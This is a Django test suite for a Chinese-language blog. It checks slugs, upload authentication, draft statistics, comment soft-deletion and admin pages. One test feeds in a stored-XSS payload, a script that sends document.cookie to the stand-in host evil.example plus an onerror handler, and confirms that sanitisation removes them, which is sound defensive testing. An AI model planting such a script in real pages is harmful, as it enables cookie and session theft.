import shutil
import tempfile
from io import BytesIO
from django.contrib.auth.models import User
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import TestCase, override_settings
from django.urls import reverse
from PIL import Image

from .models import Category, Post, Comment

TEMP_BLOG_MEDIA_ROOT = tempfile.mkdtemp()


def _make_png_file(name='test.png', mode='P'):
    buf = BytesIO()
    img = Image.new('RGB', (600, 400), (30, 144, 255))
    if mode == 'P':
        img = img.convert('P')
    img.save(buf, format='PNG')
    buf.seek(0)
    return SimpleUploadedFile(name, buf.getvalue(), content_type='image/png')


@override_settings(MEDIA_ROOT=TEMP_BLOG_MEDIA_ROOT)
class BlogSecurityAndLogicTests(TestCase):
    @classmethod
    def tearDownClass(cls):
        super().tearDownClass()
        shutil.rmtree(TEMP_BLOG_MEDIA_ROOT, ignore_errors=True)
    def setUp(self):
        self.author = User.objects.create_user('author', 'author@example.com', 'Pass123456!')
        self.author.profile.nickname = '林深见鹿'
        self.author.profile.save()

        self.reader = User.objects.create_user('reader', 'reader@example.com', 'Pass123456!')
        self.reader.profile.nickname = '清风读者'
        self.reader.profile.save()

        self.cat = Category.objects.create(name='架构实践')

    def test_chinese_slug_category_page_and_uncategorized_post(self):
        """纯中文标题与中文分类应正常生成可读路由，且删除分类后文章详情页不报错。"""
        self.assertEqual(self.cat.slug, '架构实践')

        post = Post.objects.create(
            title='深入理解现代个人博客设计',
            author=self.author,
            category=self.cat,
            content='<p>正文内容测试</p>',
            status='published',
        )
        self.assertEqual(post.slug, '深入理解现代个人博客设计')

        cat_resp = self.client.get(reverse('blog:category_posts', args=[self.cat.slug]))
        self.assertEqual(cat_resp.status_code, 200)
        self.assertContains(cat_resp, '深入理解现代个人博客设计')

        detail_resp = self.client.get(post.get_absolute_url())
        self.assertEqual(detail_resp.status_code, 200)

        # 删除分类后（SET_NULL），文章详情页依然正常渲染
        self.cat.delete()
        post.refresh_from_db()
        self.assertIsNone(post.category)
        detail_after = self.client.get(post.get_absolute_url())
        self.assertEqual(detail_after.status_code, 200)

    def test_stored_xss_sanitized_on_post_save(self):
        """恶意脚本与危险事件属性应在保存时被剥离，同时保留正常代码高亮结构。"""
        raw = (
            '<p>你好</p>'
            '<script>fetch("https://evil.example/steal?c="+document.cookie)</script>'
            '<img src="/media/posts/demo.jpg" onerror="alert(1)">'
            '<pre><code class="language-python">print("hello")</code></pre>'
        )
        post = Post.objects.create(
            title='安全测试',
            author=self.author,
            content=raw,
            status='published',
        )
        self.assertNotIn('<script', post.content)
        self.assertNotIn('onerror', post.content)
        self.assertIn('language-python', post.content)
        self.assertIn('/media/posts/demo.jpg', post.content)

    def test_ckeditor_upload_requires_authentication_and_supports_palette_png(self):
        """匿名用户上传图片必须返回 403；登录用户上传调色板 PNG 应成功压缩返回 URL。"""
        upload_url = reverse('ckeditor_upload_view')
        anon_resp = self.client.post(upload_url, {'upload': _make_png_file()})
        self.assertEqual(anon_resp.status_code, 403)

        self.client.force_login(self.author)
        auth_resp = self.client.post(upload_url, {'upload': _make_png_file()})
        self.assertEqual(auth_resp.status_code, 200)
        self.assertIn('url', auth_resp.json())

    def test_draft_not_counted_in_public_stats_and_single_flash_message(self):
        """草稿不应计入侧边栏分类数与作者公开文章数，且发布文章仅弹出 1 条消息提示。"""
        self.client.force_login(self.author)
        create_resp = self.client.post(
            reverse('blog:post_create'),
            {
                'title': '未完成草稿',
                'category': self.cat.pk,
                'content': '<p>草稿内容</p>',
                'save_draft': '1',
            },
            follow=True,
        )
        self.assertEqual(len(list(create_resp.context['messages'])), 1)

        home_resp = self.client.get(reverse('home'))
        cat_in_ctx = [c for c in home_resp.context['categories'] if c.pk == self.cat.pk][0]
        self.assertEqual(cat_in_ctx.post_count, 0)

        pub_resp = self.client.post(
            reverse('blog:post_create'),
            {
                'title': '正式发布的文章',
                'category': self.cat.pk,
                'content': '<p>正式内容</p>',
                'publish': '1',
            },
            follow=True,
        )
        self.assertEqual(len(list(pub_resp.context['messages'])), 1)

    def test_comment_soft_delete_and_cross_post_parent_protection(self):
        """有回复的评论软删除后页面不破图、禁止继续回复软删除评论，且禁止跨文章挂载父评论。"""
        post1 = Post.objects.create(title='文章一', author=self.author, content='<p>1</p>', status='published')
        post2 = Post.objects.create(title='文章二', author=self.author, content='<p>2</p>', status='published')

        c_other = Comment.objects.create(post=post2, user=self.author, content='另一篇文章的评论')

        self.client.force_login(self.reader)
        # 尝试在 post1 下把 parent_id 指向 post2 的评论
        tamper_resp = self.client.post(
            post1.get_absolute_url(),
            {'content': '跨帖注入', 'parent_id': c_other.pk},
            follow=True,
        )
        self.assertEqual(post1.comments.count(), 0)
        self.assertContains(tamper_resp, '无法回复已删除或不存在的评论')

        # 正常评论 + 子回复 + 软删除父评论
        root = Comment.objects.create(post=post1, user=self.reader, content='一楼评论')
        reply = Comment.objects.create(post=post1, user=self.author, parent=root, content='二楼回复')

        del_resp = self.client.post(reverse('blog:delete_comment', args=[root.pk]), follow=True)
        self.assertEqual(del_resp.status_code, 200)
        root.refresh_from_db()
        self.assertIsNone(root.user)
        self.assertNotContains(del_resp, 'src=""')

        # 尝试回复已软删除的评论应被拦截，不抛 IntegrityError
        reply_deleted = self.client.post(
            post1.get_absolute_url(),
            {'content': '回复已删评论', 'parent_id': root.pk},
            follow=True,
        )
        self.assertEqual(reply_deleted.status_code, 200)
        self.assertEqual(post1.comments.count(), 2)

        # 删除唯一的子回复后，已软删除的祖先评论也应被自动清理
        self.client.force_login(self.author)
        self.client.post(reverse('blog:delete_comment', args=[reply.pk]))
        self.assertEqual(post1.comments.count(), 0)


class ModernAdminConsoleTests(TestCase):
    def setUp(self):
        self.admin = User.objects.create_superuser('boss', 'boss@example.com', 'AdminPass123!')
        self.admin.profile.nickname = '站长'
        self.admin.profile.save()
        self.cat = Category.objects.create(name='工程手记')
        self.post = Post.objects.create(
            title='后台看板测试草稿',
            author=self.admin,
            category=self.cat,
            content='<p>测试后台</p>',
            status='draft',
            views=42,
        )
        self.comment = Comment.objects.create(post=self.post, user=self.admin, content='后台评论预览测试')

    def test_admin_login_dashboard_changelists_and_batch_actions(self):
        """重构后的管理后台登录页、数据看板、各模块列表页、编辑页与批量操作均应正常工作。"""
        login_resp = self.client.get(reverse('admin:login'))
        self.assertEqual(login_resp.status_code, 200)
        self.assertContains(login_resp, '创作与管理控制台')

        self.client.force_login(self.admin)

        index_resp = self.client.get(reverse('admin:index'))
        self.assertEqual(index_resp.status_code, 200)
        self.assertContains(index_resp, 'Creator Workspace')
        self.assertEqual(index_resp.context['dashboard_stats']['draft_posts'], 1)
        self.assertEqual(index_resp.context['dashboard_stats']['total_views'], 42)

        admin_urls = [
            reverse('admin:app_list', kwargs={'app_label': 'blog'}),
            reverse('admin:blog_post_changelist'),
            reverse('admin:blog_post_add'),
            reverse('admin:blog_post_change', args=[self.post.pk]),
            reverse('admin:blog_post_delete', args=[self.post.pk]),
            reverse('admin:blog_post_history', args=[self.post.pk]),
            reverse('admin:blog_category_changelist'),
            reverse('admin:blog_comment_changelist'),
            reverse('admin:auth_user_changelist'),
            reverse('admin:auth_user_change', args=[self.admin.pk]),
            reverse('admin:accounts_profile_changelist'),
            reverse('admin:notifications_notification_changelist'),
            reverse('admin:password_change'),
        ]
        for url in admin_urls:
            resp = self.client.get(url)
            self.assertEqual(resp.status_code, 200, f'Admin URL failed: {url}')

        # 测试批量发布文章动作
        action_resp = self.client.post(
            reverse('admin:blog_post_changelist'),
            {'action': 'make_published', '_selected_action': [self.post.pk]},
            follow=True,
        )
        self.assertEqual(action_resp.status_code, 200)
        self.post.refresh_from_db()
        self.assertEqual(self.post.status, 'published')

